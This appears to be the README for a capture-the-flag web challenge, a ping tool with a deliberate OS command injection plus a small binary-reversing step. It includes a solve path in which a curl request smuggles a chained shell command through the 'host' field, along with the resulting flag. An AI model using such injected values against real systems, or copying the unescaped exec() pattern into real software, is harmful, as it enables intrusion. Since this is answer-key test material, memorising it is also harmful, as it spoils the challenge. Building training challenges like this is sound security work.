# netdiag

A "ping this host for me" tool with a straight OS command injection
(web), plus a small pwn step to actually reach the flag: it only comes
out of `flagctl`, a real compiled binary sitting next to the server, and
getting it to print anything requires the right argument — found by
reading the binary, not by luck. Source lives at
`../sites/12-netdiag/` — a SvelteKit + Tailwind app (see
`../DEPLOYMENT.md`); `flagctl`/`flagctl.c` ship alongside it in that
directory, not here.

## Building & running

```bash
cd ../sites/12-netdiag
gcc -O0 -o flagctl flagctl.c   # already built, rebuild if you change the source
npm install                     # from challenges/ root, first time
npm run build && node build/index.js
```

`./flagctl` resolves relative to the Node process's own working
directory, not the built bundle's location — run `node build/index.js`
from inside `sites/12-netdiag/` itself (where `flagctl` sits next to
`package.json`), not from somewhere else.

## Deployment note

Uses `@sveltejs/adapter-node`, not `adapter-vercel` — not because of any
cross-request state (each ping+exploit attempt is independent here),
but because it needs a real Node process that can spawn `ping` and
execute a bundled ELF binary matching the deployment host's actual
architecture. That's a real assumption to double check before deploying
for the actual event: whatever host runs this needs `ping` installed and
needs `flagctl` rebuilt for (or already matching) that host's CPU/OS,
not just copied from wherever it was compiled locally.

## Solve path (verified against the built adapter-node server)

1. `/api/ping` runs `ping -c 1 -W 1 <host>` via `exec()` (always a real
   shell) with the `host` field interpolated straight into the command
   string — no allowlist, no escaping.
2. `strings flagctl` (download it, or reach it indirectly — it's right
   next to the server) reveals the required `--auth-code=1337-h4x`
   argument. It does **not** reveal the flag itself — that's
   XOR-obfuscated in the binary, so you have to actually run it, not
   just grep it.
3. Inject a chained command as the "host":

```
$ curl -s -X POST http://localhost:3012/api/ping -H "Content-Type: application/json" \
    -d '{"host":"127.0.0.1; ./flagctl --auth-code=1337-h4x"}'
...
flag{cmd_1nj3ct10n_m33ts_th3_sh3ll}
```

## TODO (organizer)

- [ ] Deploy to Render (or similar persistent-process host — see
      deployment note above), update `site_url` in the hub's
      `content.ts`
- [ ] Rebuild `flagctl` on/for the actual deployment host rather than
      copying the locally-compiled one, to be sure the architecture
      matches
- [ ] Sandbox this before it goes live for real — it's a genuine command
      injection into a real shell, don't run it anywhere that isn't
      isolated/disposable
